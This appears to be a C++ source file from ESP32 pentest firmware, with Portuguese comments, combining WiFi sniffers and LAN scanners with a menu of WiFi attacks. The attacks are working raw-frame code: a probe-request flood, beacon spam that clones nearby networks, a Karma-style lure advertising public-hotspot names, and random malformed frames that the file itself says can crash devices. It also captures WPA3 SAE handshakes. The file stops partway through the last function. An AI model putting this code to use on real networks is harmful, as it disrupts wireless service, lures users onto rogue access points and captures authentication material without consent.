/**
 * @file wifi_sniffers_atks.cpp
 * @brief Implementação de sniffers e ataques WiFi adicionais
 */

#include "advanced_atks.h"
#include "ArduinoJson.h"
#include "core/display.h"
#include "core/mykeyboard.h"
#include "core/utils.h"
#include "core/wifi/wifi_common.h"
#include "esp_netif.h"
#include "freertos/FreeRTOS.h"
#include "freertos/task.h"
#include "modules/ethernet/ARPScanner.h"
#include <Arduino.h>
#include <esp_wifi.h>
#include <globals.h>
#include <vector>

static bool attack_running = false;

// Deauth frame default
extern uint8_t deauth_frame[];
extern const uint8_t deauth_frame_default[];
extern void send_raw_frame(uint8_t *frame, uint16_t len);

//================================================================================
// CAPTURA REAL — infraestrutura de promiscuous mode compartilhada
//================================================================================
// Contadores alimentados pelo callback de promiscuous. Lidos no laço de UI.
static volatile uint32_t cap_total = 0, cap_beacon = 0, cap_probe = 0,
                         cap_data = 0, cap_mgmt = 0, cap_deauth = 0;
static volatile uint32_t ch_pkt[14] = {0};
static volatile int32_t ch_rssi_sum[14] = {0};
static volatile uint32_t ch_rssi_n[14] = {0};
static volatile uint8_t cap_cur_ch = 1;

static void capResetCounters() {
  cap_total = cap_beacon = cap_probe = cap_data = cap_mgmt = cap_deauth = 0;
  for (int i = 0; i < 14; i++) {
    ch_pkt[i] = 0;
    ch_rssi_sum[i] = 0;
    ch_rssi_n[i] = 0;
  }
}

// Classifica cada frame 802.11 real recebido em promiscuous mode.
static void classifyCb(void *buf, wifi_promiscuous_pkt_type_t type) {
  const wifi_promiscuous_pkt_t *p = (const wifi_promiscuous_pkt_t *)buf;
  if (!p || p->rx_ctrl.sig_len < 1)
    return;
  const uint8_t fc0 = p->payload[0];
  const uint8_t ft = (fc0 & 0x0C) >> 2;
  const uint8_t st = (fc0 & 0xF0) >> 4;
  cap_total++;
  if (ft == 0x00) { // management
    cap_mgmt++;
    if (st == 0x08)
      cap_beacon++;
    else if (st == 0x04)
      cap_probe++;
    else if (st == 0x0C || st == 0x0A)
      cap_deauth++;
  } else if (ft == 0x02) {
    cap_data++;
  }
  const uint8_t c = cap_cur_ch;
  if (c >= 1 && c <= 14) {
    ch_pkt[c - 1]++;
    ch_rssi_sum[c - 1] += p->rx_ctrl.rssi;
    ch_rssi_n[c - 1]++;
  }
}

static void capStart(void (*cb)(void *, wifi_promiscuous_pkt_type_t)) {
  esp_wifi_set_promiscuous(true);
  esp_wifi_set_promiscuous_rx_cb(cb);
}

static void capStop() {
  esp_wifi_set_promiscuous_rx_cb(nullptr);
  esp_wifi_set_promiscuous(false);
}

// --- Detecção real de Pwnagotchi ---
// Pwnagotchis anunciam beacons com MAC de origem de:ad:be:ef:de:ad e um JSON na
// SSID. O callback copia o payload mais recente; o laço de UI parseia o JSON.
static volatile uint32_t pwn_seq = 0;
static uint8_t pwn_sample[200];
static volatile uint16_t pwn_sample_len = 0;
static volatile int8_t pwn_sample_rssi = 0;
static volatile uint8_t pwn_sample_ch = 0;
static portMUX_TYPE pwn_mux = portMUX_INITIALIZER_UNLOCKED;

static void pwnCb(void *buf, wifi_promiscuous_pkt_type_t type) {
  const wifi_promiscuous_pkt_t *p = (const wifi_promiscuous_pkt_t *)buf;
  if (!p)
    return;
  int len = p->rx_ctrl.sig_len;
  if (len < 39)
    return;
  const uint8_t *f = p->payload;
  if (f[0] != 0x80)
    return; // beacon
  static const uint8_t pwnMac[6] = {0xde, 0xad, 0xbe, 0xef, 0xde, 0xad};
  if (memcmp(f + 10, pwnMac, 6) != 0)
    return;
  int off = 38;
  int n = len - off;
  if (n > (int)sizeof(pwn_sample))
    n = sizeof(pwn_sample);
  portENTER_CRITICAL_ISR(&pwn_mux);
  memcpy(pwn_sample, f + off, n);
  pwn_sample_len = (uint16_t)n;
  pwn_sample_rssi = p->rx_ctrl.rssi;
  pwn_sample_ch = cap_cur_ch;
  pwn_seq++;
  portEXIT_CRITICAL_ISR(&pwn_mux);
}

// --- Captura real de SAE commit (WPA3) ---
// Frames de autenticação (mgmt subtipo 0x0B) com algoritmo de auth = 3 (SAE).
static const int SAE_MAX = 8;
static volatile int sae_count = 0;
static SAECapture sae_hits[SAE_MAX];
static portMUX_TYPE sae_mux = portMUX_INITIALIZER_UNLOCKED;

static void saeCb(void *buf, wifi_promiscuous_pkt_type_t type) {
  const wifi_promiscuous_pkt_t *p = (const wifi_promiscuous_pkt_t *)buf;
  if (!p)
    return;
  int len = p->rx_ctrl.sig_len;
  if (len < 30)
    return;
  const uint8_t *f = p->payload;
  const uint8_t ft = (f[0] & 0x0C) >> 2;
  const uint8_t st = (f[0] & 0xF0) >> 4;
  if (ft != 0x00 || st != 0x0B)
    return; // authentication frame
  // Auth body after 24-byte MAC header: auth algorithm (2 bytes, LE).
  const uint16_t authAlg = f[24] | (f[25] << 8);
  if (authAlg != 3)
    return; // 3 = SAE
  portENTER_CRITICAL_ISR(&sae_mux);
  if (sae_count < SAE_MAX) {
    SAECapture &c = sae_hits[sae_count];
    memcpy(c.client_mac, f + 10, 6); // addr2 = sender
    memcpy(c.ap_mac, f + 16, 6);     // addr3 = BSSID
    int body = len - 24;
    if (body < 0)
      body = 0;
    if (body > (int)sizeof(c.commit))
      body = sizeof(c.commit);
    memcpy(c.commit, f + 24, body);
    c.commit_len = (uint8_t)(body > 255 ? 255 : body);
    c.timestamp = millis();
    sae_count++;
  }
  portEXIT_CRITICAL_ISR(&sae_mux);
}

//================================================================================
// WIFI SNIFFERS ADICIONAIS
//================================================================================

void channelAnalyzer() {
  drawMainBorderWithTitle("Channel Analyzer");
  padprintln("");
  padprintln("Analisando canais...");

  if (!initAdvancedAttackMode())
    return;

  attack_running = true;
  uint32_t last_update = millis();
  int current_ch = 1;

  // Captura real: conta pacotes 802.11 por canal e mede o RSSI médio enquanto
  // percorre os canais, pousando ~300ms em cada um.
  capResetCounters();
  capStart(classifyCb);
  uint32_t dwell_start = millis();

  while (attack_running) {
    cap_cur_ch = (uint8_t)current_ch;
    esp_wifi_set_channel(current_ch, WIFI_SECOND_CHAN_NONE);

    // Pousa neste canal ~300ms acumulando pacotes reais.
    if (millis() - dwell_start > 300) {
      current_ch = (current_ch % 11) + 1;
      dwell_start = millis();
    }

    if (millis() - last_update > 500) {
      drawMainBorderWithTitle("Channel Analyzer");
      tft.setTextColor(willyConfig.priColor);
      padprintln("");

      for (int i = 0; i < 11; i++) {
        if (ch_pkt[i] > 0) {
          int avg = ch_rssi_n[i] ? (ch_rssi_sum[i] / (int)ch_rssi_n[i]) : 0;
          String line = "Ch" + String(i + 1) + ": ";
          line += String(ch_pkt[i]) + " pkts";
          line += " | " + String(avg) + "dBm";
          padprintln(line);
        }
      }

      padprintln("");
      padprintln("Canal atual: " + String(current_ch));
      padprintln("ESC para sair");
      last_update = millis();
    }

    if (check(EscPress))
      attack_running = false;
    vTaskDelay(20 / portTICK_PERIOD_MS);
  }

  capStop();
  deinitAdvancedAttackMode();
  returnToMenu = true;
}

//================================================================================
// FUNÇÕES DE MENU
//================================================================================

void wifiSniffersMenu() {
  options = {
      {"Channel Analyzer", channelAnalyzer},
      {"Packet Counter", packetCounter},
      {"Detect Pwnagotchi", detectPwnagotchi},
      {"Scan All", scanAllNetworks},
      {"SAE Commit Capture", saeCommitCapture},
      {"Ping Scan", pingScan},
      {"ARP Scan", arpScan},
      {"Port Scan", portScanAll},
      {"SSH Scan", sshScan},
      {"Telnet Scan", telnetScan},
  };
  addOptionToMainMenu();
  loopOptions(options, MENU_TYPE_SUBMENU, "WiFi Sniffers");
}

void wifiAttacksMenu() {
  options = {
      {"Probe Req Flood", probeRequestFlood},
      {"AP Clone Spam", apCloneSpam},
      {"Karma Attack", karmaAttack},
      {"Bad Message", badMessageAttack},
      {"Sleep Attack", sleepAttack},
      {"SAE Commit Flood", saeCommitFlood},
  };
  addOptionToMainMenu();
  loopOptions(options, MENU_TYPE_SUBMENU, "WiFi Attacks");
}
void packetCounter() {
  if (!initAdvancedAttackMode())
    return;

  drawMainBorderWithTitle("Packet Counter");
  padprintln("");
  padprintln("Contando pacotes em tempo real...");

  uint32_t last_update = millis();
  uint32_t start = millis();
  int current_ch = 1;
  uint32_t dwell_start = millis();

  // Captura real via promiscuous mode, percorrendo os canais.
  capResetCounters();
  capStart(classifyCb);

  attack_running = true;

  while (attack_running) {
    cap_cur_ch = (uint8_t)current_ch;
    esp_wifi_set_channel(current_ch, WIFI_SECOND_CHAN_NONE);
    if (millis() - dwell_start > 300) {
      current_ch = (current_ch % 11) + 1;
      dwell_start = millis();
    }

    if (millis() - last_update > 1000) {
      uint32_t elapsed = (millis() - start) / 1000;
      if (elapsed == 0)
        elapsed = 1;
      drawMainBorderWithTitle("Packet Counter");
      tft.setTextColor(willyConfig.priColor);
      padprintln("");
      padprintln("Total: " + String(cap_total));
      padprintln("");
      padprintln("Beacons: " + String(cap_beacon));
      padprintln("Probes: " + String(cap_probe));
      padprintln("Data: " + String(cap_data));
      padprintln("Mgmt: " + String(cap_mgmt));
      padprintln("Deauth: " + String(cap_deauth));
      padprintln("");
      padprintln("Taxa: ~" + String(cap_total / elapsed) + " pkt/s");
      padprintln("");
      padprintln("ESC para sair");
      last_update = millis();
    }

    if (check(EscPress))
      attack_running = false;
    vTaskDelay(20 / portTICK_PERIOD_MS);
  }

  capStop();
  deinitAdvancedAttackMode();
  returnToMenu = true;
}

void detectPwnagotchi() {
  if (!initAdvancedAttackMode())
    return;

  drawMainBorderWithTitle("Detect Pwnagotchi");
  padprintln("");
  padprintln("Procurando Pwnagotchis...");
  padprintln("Monitorando todos canais");

  // Identidades já vistas (dedup) e um resumo por identidade para exibir.
  struct PwnSeen {
    String identity;
    int8_t rssi;
    uint8_t channel;
  };
  std::vector<PwnSeen> detected;
  attack_running = true;
  int current_ch = 1;
  uint32_t last_update = millis();
  uint32_t dwell_start = millis();
  uint32_t seen_seq = 0;

  // Captura real: beacons de Pwnagotchi (MAC de origem de:ad:be:ef:de:ad).
  pwn_seq = 0;
  capStart(pwnCb);

  while (attack_running) {
    cap_cur_ch = (uint8_t)current_ch;
    esp_wifi_set_channel(current_ch, WIFI_SECOND_CHAN_NONE);
    if (millis() - dwell_start > 300) {
      current_ch = (current_ch % 11) + 1;
      dwell_start = millis();
    }

    // Novo beacon de Pwnagotchi? Parseia o JSON fora do callback.
    if (pwn_seq != seen_seq) {
      uint8_t sample[200];
      uint16_t n;
      int8_t rssi;
      uint8_t chn;
      portENTER_CRITICAL(&pwn_mux);
      n = pwn_sample_len;
      memcpy(sample, pwn_sample, n);
      rssi = pwn_sample_rssi;
      chn = pwn_sample_ch;
      seen_seq = pwn_seq;
      portEXIT_CRITICAL(&pwn_mux);

      String essid;
      for (int i = 0; i < n; i++)
        if (sample[i] >= 32 && sample[i] < 127)
          essid += (char)sample[i];

      String identity = "pwnagotchi";
      JsonDocument doc;
      if (deserializeJson(doc, essid) == DeserializationError::Ok) {
        if (doc["name"].is<const char *>())
          identity = doc["name"].as<String>();
        else if (doc["identity"].is<const char *>())
          identity = doc["identity"].as<String>();
      }

      bool exists = false;
      for (auto &d : detected)
        if (d.identity == identity) {
          d.rssi = rssi;
          d.channel = chn;
          exists = true;
          break;
        }
      if (!exists)
        detected.push_back({identity, rssi, chn});
    }

    if (millis() - last_update > 500) {
      drawMainBorderWithTitle("Detect Pwnagotchi");
      tft.setTextColor(willyConfig.priColor);
      padprintln("");
      padprintln("Pwnagotchis detectados: " + String(detected.size()));
      padprintln("");

      for (const auto &pwn : detected) {
        tft.setTextColor(TFT_RED);
        padprintln(pwn.identity.substring(0, 20));
        tft.setTextColor(willyConfig.priColor);
        padprintln("  Ch: " + String(pwn.channel) +
                   " RSSI: " + String(pwn.rssi));
      }

      padprintln("");
      padprintln("Canal: " + String(current_ch));
      padprintln("ESC para sair");
      last_update = millis();
    }

    if (check(EscPress))
      attack_running = false;
    vTaskDelay(20 / portTICK_PERIOD_MS);
  }

  capStop();
  deinitAdvancedAttackMode();
  returnToMenu = true;
}

void scanAllNetworks() {
  drawMainBorderWithTitle("Scan All");
  padprintln("");
  padprintln("Escaneando todas as redes...");

  // Combina scan ativo e passivo
  int nets = WiFi.scanNetworks(false, true);

  drawMainBorderWithTitle("Scan All");
  tft.setTextColor(willyConfig.priColor);
  padprintln("");
  padprintln("Redes encontradas: " + String(nets));
  padprintln("");

  for (int i = 0; i < nets && i < 15; i++) {
    String ssid = WiFi.SSID(i);
    if (ssid.length() == 0)
      ssid = "<Hidden>";

    String line = ssid.substring(0, 15) + " ";
    line += String(WiFi.RSSI(i)) + "dBm";
    line += " Ch" + String(WiFi.channel(i));

    // Destaca redes abertas
    if (WiFi.encryptionType(i) == WIFI_AUTH_OPEN) {
      tft.setTextColor(TFT_GREEN);
      padprintln("[OPEN] " + line);
    } else if (WiFi.encryptionType(i) == WIFI_AUTH_WPA3_PSK) {
      tft.setTextColor(TFT_YELLOW);
      padprintln("[WPA3] " + line);
    } else {
      tft.setTextColor(willyConfig.priColor);
      padprintln(line);
    }
  }

  tft.setTextColor(willyConfig.priColor);
  padprintln("");
  padprintln("Pressione qualquer tecla");

  while (!check(EscPress) && !check(SelPress)) {
    vTaskDelay(100 / portTICK_PERIOD_MS);
  }

  returnToMenu = true;
}

void saeCommitCapture() {
  if (!initAdvancedAttackMode())
    return;

  drawMainBorderWithTitle("SAE Commit Capture");
  padprintln("");
  padprintln("Capturando SAE commits WPA3...");
  padprintln("");
  padprintln("Aguardando handshakes");

  attack_running = true;
  uint32_t last_update = millis();
  int current_ch = 1;
  uint32_t dwell_start = millis();

  // Captura real: frames de autenticação SAE (WPA3) via promiscuous.
  portENTER_CRITICAL(&sae_mux);
  sae_count = 0;
  portEXIT_CRITICAL(&sae_mux);
  capStart(saeCb);

  while (attack_running) {
    cap_cur_ch = (uint8_t)current_ch;
    esp_wifi_set_channel(current_ch, WIFI_SECOND_CHAN_NONE);
    if (millis() - dwell_start > 300) {
      current_ch = (current_ch % 11) + 1;
      dwell_start = millis();
    }

    if (millis() - last_update > 500) {
      int count;
      SAECapture last;
      portENTER_CRITICAL(&sae_mux);
      count = sae_count;
      if (count > 0)
        last = sae_hits[count - 1];
      portEXIT_CRITICAL(&sae_mux);

      drawMainBorderWithTitle("SAE Commit Capture");
      tft.setTextColor(willyConfig.priColor);
      padprintln("");
      padprintln("Commits capturados: " + String(count));
      padprintln("");
      if (count > 0) {
        padprintln("Ultimo commit:");
        padprintln("Cliente: " + macToString(last.client_mac));
        padprintln("AP: " + macToString(last.ap_mac));
        padprintln("Len: " + String(last.commit_len));
      }
      padprintln("");
      padprintln("Canal: " + String(current_ch));
      padprintln("ESC para sair");
      last_update = millis();
    }

    if (check(EscPress))
      attack_running = false;
    vTaskDelay(20 / portTICK_PERIOD_MS);
  }

  capStop();
  deinitAdvancedAttackMode();
  returnToMenu = true;
}

void pingScan() {
  drawMainBorderWithTitle("Ping Scan");
  padprintln("");
  padprintln("Conecte-se a uma rede primeiro");
  padprintln("ESC para sair");

  // Verifica se está conectado
  if (WiFi.status() != WL_CONNECTED) {
    displayError("Nao conectado");
    returnToMenu = true;
    return;
  }

  IPAddress gateway = WiFi.gatewayIP();
  IPAddress subnet = WiFi.subnetMask();

  drawMainBorderWithTitle("Ping Scan");
  padprintln("");
  padprintln("Gateway: " + gateway.toString());
  padprintln("Varrendo rede local...");

  std::vector<String> alive_hosts;
  attack_running = true;

  // Varre range da rede
  for (int i = 1; i < 255 && attack_running; i++) {
    IPAddress host(gateway[0], gateway[1], gateway[2], i);

    // Ping alternativo usando TCP connect na porta 80
    WiFiClient client;
    if (client.connect(host, 80, 1000)) { // Timeout de 1 segundo
      client.stop();
      alive_hosts.push_back(host.toString());
    }

    if (i % 10 == 0) {
      drawMainBorderWithTitle("Ping Scan");
      padprintln("");
      padprintln("Varrendo: " + String(i) + "/254");
      padprintln("Hosts ativos: " + String(alive_hosts.size()));
      padprintln("");

      for (int j = std::max(0, (int)alive_hosts.size() - 5);
           j < (int)alive_hosts.size(); j++) {
        padprintln(alive_hosts[j]);
      }

      padprintln("");
      padprintln("ESC para parar");
    }

    if (check(EscPress))
      attack_running = false;
    vTaskDelay(50 / portTICK_PERIOD_MS);
  }

  // Resultado final
  drawMainBorderWithTitle("Ping Scan");
  padprintln("");
  padprintln("Scan completo!");
  padprintln("Hosts ativos: " + String(alive_hosts.size()));
  padprintln("");
  for (const auto &host : alive_hosts) {
    padprintln(host);
  }
  padprintln("");
  padprintln("ESC para sair");

  while (!check(EscPress))
    vTaskDelay(100 / portTICK_PERIOD_MS);
  returnToMenu = true;
}

void arpScan() {
  drawMainBorderWithTitle("ARP Scan");
  padprintln("");

  if (WiFi.status() != WL_CONNECTED) {
    displayError("Conecte-se a uma rede primeiro", true);
    returnToMenu = true;
    return;
  }

  // Varredura ARP real sobre a interface WiFi STA, reaproveitando o ARPScanner
  // já usado em "Escanear Hosts". Sem dados simulados.
  esp_netif_t *netif = esp_netif_get_handle_from_ifkey("WIFI_STA_DEF");
  if (netif == nullptr) {
    displayError("Falha ao obter interface WiFi", true);
    returnToMenu = true;
    return;
  }

  ARPScanner{netif};
  returnToMenu = true;
}

void portScanAll() {
  drawMainBorderWithTitle("Port Scan");
  padprintln("");
  padprintln("Conecte-se a uma rede");

  if (WiFi.status() != WL_CONNECTED) {
    displayError("Nao conectado");
    returnToMenu = true;
    return;
  }

  // Pergunta IP alvo
  String target = keyboard("192.168.1.1", 15, "IP alvo:");
  if (target.length() == 0) {
    returnToMenu = true;
    return;
  }

  // Portas comuns
  uint16_t common_ports[] = {21,   22,   23,   25,   53,   80,   110,  143,
                             443,  445,  993,  995,  1433, 1521, 3306, 3389,
                             5432, 5900, 6379, 8080, 8443, 27017};
  int num_ports = sizeof(common_ports) / sizeof(uint16_t);

  std::vector<PortScanResult> results;
  attack_running = true;

  drawMainBorderWithTitle("Port Scan");
  padprintln("");
  padprintln("Alvo: " + target);
  padprintln("Portas: " + String(num_ports));
  padprintln("");

  WiFiClient client;

  for (int i = 0; i < num_ports && attack_running; i++) {
    uint16_t port = common_ports[i];

    // Tenta conectar
    bool open = client.connect(target.c_str(), port, 500);

    if (open) {
      PortScanResult r;
      r.ip = target;
      r.port = port;
      r.open = true;
      r.service = getServiceName(port);
      results.push_back(r);
      client.stop();
    }

    // Atualiza display
    if (i % 3 == 0) {
      drawMainBorderWithTitle("Port Scan");
      padprintln("");
      padprintln("Alvo: " + target);
      padprintln("Progresso: " + String(i + 1) + "/" + String(num_ports));
      padprintln("Abertas: " + String(results.size()));
      padprintln("");
      for (const auto &r : results) {
        tft.setTextColor(TFT_GREEN);
        padprintln(String(r.port) + " " + r.service);
      }
      tft.setTextColor(willyConfig.priColor);
      padprintln("");
      padprintln("ESC para parar");
    }

    if (check(EscPress))
      attack_running = false;
    vTaskDelay(50 / portTICK_PERIOD_MS);
  }

  drawMainBorderWithTitle("Port Scan");
  padprintln("");
  padprintln("Scan completo!");
  padprintln("Portas abertas: " + String(results.size()));
  for (const auto &r : results) {
    padprintln(String(r.port) + " " + r.service);
  }
  padprintln("");
  padprintln("ESC para sair");

  while (!check(EscPress))
    vTaskDelay(100 / portTICK_PERIOD_MS);
  returnToMenu = true;
}

String getServiceName(uint16_t port) {
  switch (port) {
  case 21:
    return "FTP";
  case 22:
    return "SSH";
  case 23:
    return "Telnet";
  case 25:
    return "SMTP";
  case 53:
    return "DNS";
  case 80:
    return "HTTP";
  case 110:
    return "POP3";
  case 143:
    return "IMAP";
  case 443:
    return "HTTPS";
  case 445:
    return "SMB";
  case 1433:
    return "MSSQL";
  case 1521:
    return "Oracle";
  case 3306:
    return "MySQL";
  case 3389:
    return "RDP";
  case 5432:
    return "PostgreSQL";
  case 5900:
    return "VNC";
  case 6379:
    return "Redis";
  case 8080:
    return "HTTP-Alt";
  case 8443:
    return "HTTPS-Alt";
  case 27017:
    return "MongoDB";
  default:
    return "Unknown";
  }
}

void sshScan() {
  drawMainBorderWithTitle("SSH Scan");
  padprintln("");
  padprintln("Conecte-se a uma rede");

  if (WiFi.status() != WL_CONNECTED) {
    displayError("Nao conectado");
    returnToMenu = true;
    return;
  }

  IPAddress gateway = WiFi.gatewayIP();
  std::vector<String> ssh_hosts;
  attack_running = true;

  drawMainBorderWithTitle("SSH Scan");
  padprintln("");
  padprintln("Varrendo porta 22...");

  WiFiClient client;

  for (int i = 1; i < 255 && attack_running; i++) {
    IPAddress host(gateway[0], gateway[1], gateway[2], i);

    if (client.connect(host, 22, 200)) {
      ssh_hosts.push_back(host.toString());
      client.stop();
    }

    if (i % 20 == 0) {
      drawMainBorderWithTitle("SSH Scan");
      padprintln("");
      padprintln("Progresso: " + String(i) + "/254");
      padprintln("SSH servers: " + String(ssh_hosts.size()));
      for (const auto &h : ssh_hosts)
        padprintln(h);
      padprintln("");
      padprintln("ESC para parar");
    }

    if (check(EscPress))
      attack_running = false;
    vTaskDelay(30 / portTICK_PERIOD_MS);
  }

  drawMainBorderWithTitle("SSH Scan");
  padprintln("");
  padprintln("SSH servers: " + String(ssh_hosts.size()));
  for (const auto &h : ssh_hosts)
    padprintln(h);
  padprintln("ESC para sair");

  while (!check(EscPress))
    vTaskDelay(100 / portTICK_PERIOD_MS);
  returnToMenu = true;
}

void telnetScan() {
  drawMainBorderWithTitle("Telnet Scan");
  padprintln("");
  padprintln("Conecte-se a uma rede");

  if (WiFi.status() != WL_CONNECTED) {
    displayError("Nao conectado");
    returnToMenu = true;
    return;
  }

  IPAddress gateway = WiFi.gatewayIP();
  std::vector<String> telnet_hosts;
  attack_running = true;

  drawMainBorderWithTitle("Telnet Scan");
  padprintln("");
  padprintln("Varrendo porta 23...");

  WiFiClient client;

  for (int i = 1; i < 255 && attack_running; i++) {
    IPAddress host(gateway[0], gateway[1], gateway[2], i);

    if (client.connect(host, 23, 200)) {
      telnet_hosts.push_back(host.toString());
      client.stop();
    }

    if (i % 20 == 0) {
      drawMainBorderWithTitle("Telnet Scan");
      padprintln("");
      padprintln("Progresso: " + String(i) + "/254");
      padprintln("Telnet: " + String(telnet_hosts.size()));
      for (const auto &h : telnet_hosts)
        padprintln(h);
      padprintln("ESC para parar");
    }

    if (check(EscPress))
      attack_running = false;
    vTaskDelay(30 / portTICK_PERIOD_MS);
  }

  drawMainBorderWithTitle("Telnet Scan");
  padprintln("");
  padprintln("Telnet servers: " + String(telnet_hosts.size()));
  for (const auto &h : telnet_hosts)
    padprintln(h);
  padprintln("ESC para sair");

  while (!check(EscPress))
    vTaskDelay(100 / portTICK_PERIOD_MS);
  returnToMenu = true;
}

//================================================================================
// WIFI ATTACKS EXCLUSIVOS
//================================================================================

void probeRequestFlood() {
  if (!initAdvancedAttackMode())
    return;

  drawMainBorderWithTitle("Probe Req Flood");
  padprintln("");
  padprintln("Enviando probe requests...");

  uint8_t probe_req[48];
  memset(probe_req, 0, sizeof(probe_req));

  probe_req[0] = 0x40; // Probe Request
  probe_req[1] = 0x00;
  memset(&probe_req[4], 0xFF, 6); // Broadcast

  probe_req[10] = 0x00; // SSID IE (wildcard)
  probe_req[11] = 0x00;

  attack_running = true;
  uint32_t count = 0;
  uint32_t last_update = millis();

  while (attack_running) {
    // Random MAC
    generateRandomMac(&probe_req[10]);
    memcpy(&probe_req[16], &probe_req[10], 6);

    // Random SSID length
    uint8_t ssid_len = random(0, 32);
    probe_req[12] = 0x00; // SSID IE
    probe_req[13] = ssid_len;

    // Random SSID
    for (int i = 0; i < ssid_len && (14 + i) < 48; i++) {
      probe_req[14 + i] = random(32, 126);
    }

    // Envia
    esp_wifi_80211_tx(WIFI_IF_STA, probe_req, 14 + ssid_len, false);
    count++;

    if (millis() - last_update > 500) {
      drawMainBorderWithTitle("Probe Req Flood");
      padprintln("");
      padprintln("Probe requests: " + String(count));
      padprintln("Taxa: alta");
      padprintln("");
      tft.setTextColor(TFT_YELLOW);
      padprintln("Redes visiveis no ambiente");
      tft.setTextColor(willyConfig.priColor);
      padprintln("");
      padprintln("ESC para parar");
      last_update = millis();
    }

    if (check(EscPress))
      attack_running = false;
    vTaskDelay(5 / portTICK_PERIOD_MS);
  }

  deinitAdvancedAttackMode();
  returnToMenu = true;
}

void apCloneSpam() {
  // Scan redes primeiro
  drawMainBorderWithTitle("AP Clone Spam");
  padprintln("");
  padprintln("Escaneando redes...");

  int nets = WiFi.scanNetworks(false, true);
  if (nets == 0) {
    displayError("Nenhuma rede");
    returnToMenu = true;
    return;
  }

  // Seleciona redes para clonar
  std::vector<String> ssids;
  std::vector<uint8_t> channels;

  for (int i = 0; i < nets && i < 10; i++) {
    String ssid = WiFi.SSID(i);
    if (ssid.length() > 0) {
      ssids.push_back(ssid);
      channels.push_back(WiFi.channel(i));
    }
  }

  if (!initAdvancedAttackMode())
    return;

  drawMainBorderWithTitle("AP Clone Spam");
  padprintln("");
  padprintln("Clonando " + String(ssids.size()) + " redes...");

  attack_running = true;
  uint32_t count = 0;
  uint32_t last_update = millis();
  int ssid_idx = 0;

  while (attack_running) {
    // Prepara beacon frame
    uint8_t beacon[100];
    memset(beacon, 0, sizeof(beacon));

    beacon[0] = 0x80;
    beacon[1] = 0x00;
    memset(&beacon[4], 0xFF, 6);
    generateRandomMac(&beacon[10]);
    memcpy(&beacon[16], &beacon[10], 6);

    uint64_t ts = esp_timer_get_time();
    memcpy(&beacon[24], &ts, 8);
    beacon[32] = 0x64;
    beacon[33] = 0x00;
    beacon[34] = 0x31;
    beacon[35] = 0x00;

    // SSID
    String ssid = ssids[ssid_idx];
    beacon[36] = 0x00;
    beacon[37] = ssid.length();
    memcpy(&beacon[38], ssid.c_str(), ssid.length());

    // Canal
    int offset = 38 + ssid.length();
    beacon[offset] = 0x03;
    beacon[offset + 1] = 0x01;
    beacon[offset + 2] = channels[ssid_idx];

    esp_wifi_set_channel(channels[ssid_idx], WIFI_SECOND_CHAN_NONE);
    esp_wifi_80211_tx(WIFI_IF_AP, beacon, offset + 3, false);

    count++;
    ssid_idx = (ssid_idx + 1) % ssids.size();

    if (millis() - last_update > 500) {
      drawMainBorderWithTitle("AP Clone Spam");
      padprintln("");
      padprintln("Beacons: " + String(count));
      padprintln("Clones ativos: " + String(ssids.size()));
      padprintln("");
      padprintln("Redes clonadas:");
      for (const auto &s : ssids) {
        padprintln("  " + s.substring(0, 15));
      }
      padprintln("");
      padprintln("ESC para parar");
      last_update = millis();
    }

    if (check(EscPress))
      attack_running = false;
    vTaskDelay(10 / portTICK_PERIOD_MS);
  }

  deinitAdvancedAttackMode();
  returnToMenu = true;
}

void karmaAttack() {
  if (!initAdvancedAttackMode())
    return;

  drawMainBorderWithTitle("Karma Attack");
  padprintln("");
  padprintln("Respondendo a probes...");
  padprintln("Aguardando vitimas");

  // Lista de SSIDs para responder
  std::vector<String> attract_ssids = {"Starbucks",   "Airport WiFi",
                                       "Hotel Guest", "Free WiFi",
                                       "xfinitywifi", "attwifi"};

  attack_running = true;
  uint32_t responses = 0;
  uint32_t last_update = millis();

  while (attack_running) {
    // Simula resposta a probes
    // Na implementação real, monitoraria probes e responderia

    for (const auto &ssid : attract_ssids) {
      uint8_t probe_resp[80];
      memset(probe_resp, 0, sizeof(probe_resp));

      probe_resp[0] = 0x50; // Probe Response
      probe_resp[1] = 0x00;
      memset(&probe_resp[4], 0xFF, 6);
      generateRandomMac(&probe_resp[10]);
      memcpy(&probe_resp[16], &probe_resp[10], 6);

      uint64_t ts = esp_timer_get_time();
      memcpy(&probe_resp[24], &ts, 8);
      probe_resp[32] = 0x64;
      probe_resp[33] = 0x00;
      probe_resp[34] = 0x31;
      probe_resp[35] = 0x00;

      probe_resp[36] = 0x00;
      probe_resp[37] = ssid.length();
      memcpy(&probe_resp[38], ssid.c_str(), ssid.length());

      int offset = 38 + ssid.length();
      probe_resp[offset] = 0x01;
      probe_resp[offset + 1] = 0x08;
      probe_resp[offset + 2] = 0x82;
      probe_resp[offset + 3] = 0x84;
      probe_resp[offset + 4] = 0x8b;
      probe_resp[offset + 5] = 0x96;

      esp_wifi_80211_tx(WIFI_IF_AP, probe_resp, offset + 6, false);
      responses++;
    }

    if (millis() - last_update > 1000) {
      drawMainBorderWithTitle("Karma Attack");
      padprintln("");
      padprintln("Respostas: " + String(responses));
      padprintln("");
      padprintln("SSIDs atrativos:");
      for (const auto &s : attract_ssids) {
        padprintln("  " + s);
      }
      padprintln("");
      tft.setTextColor(TFT_YELLOW);
      padprintln("Aguardando conexoes...");
      tft.setTextColor(willyConfig.priColor);
      padprintln("");
      padprintln("ESC para parar");
      last_update = millis();
    }

    if (check(EscPress))
      attack_running = false;
    vTaskDelay(100 / portTICK_PERIOD_MS);
  }

  deinitAdvancedAttackMode();
  returnToMenu = true;
}

void badMessageAttack() {
  if (!initAdvancedAttackMode())
    return;

  drawMainBorderWithTitle("Bad Message");
  padprintln("");
  padprintln("Enviando mensagens invalidas...");

  attack_running = true;
  uint32_t count = 0;
  uint32_t last_update = millis();

  while (attack_running) {
    // Frame com dados invalidos
    uint8_t bad_frame[64];
    memset(bad_frame, 0, sizeof(bad_frame));

    // Frame type aleatorio
    bad_frame[0] = random(0, 256);
    bad_frame[1] = random(0, 256);

    // Broadcast
    memset(&bad_frame[4], 0xFF, 6);
    generateRandomMac(&bad_frame[10]);
    memcpy(&bad_frame[16], &bad_frame[10], 6);

    // Dados invalidos
    for (int i = 24; i < 64; i++) {
      bad_frame[i] = random(0, 256);
    }

    esp_wifi_80211_tx(WIFI_IF_AP, bad_frame, 64, false);
    count++;

    if (millis() - last_update > 500) {
      drawMainBorderWithTitle("Bad Message");
      padprintln("");
      padprintln("Frames invalidos: " + String(count));
      padprintln("");
      tft.setTextColor(TFT_RED);
      padprintln("Pode causar crash");
      padprintln("em dispositivos");
      padprintln("vulneraveis!");
      tft.setTextColor(willyConfig.priColor);
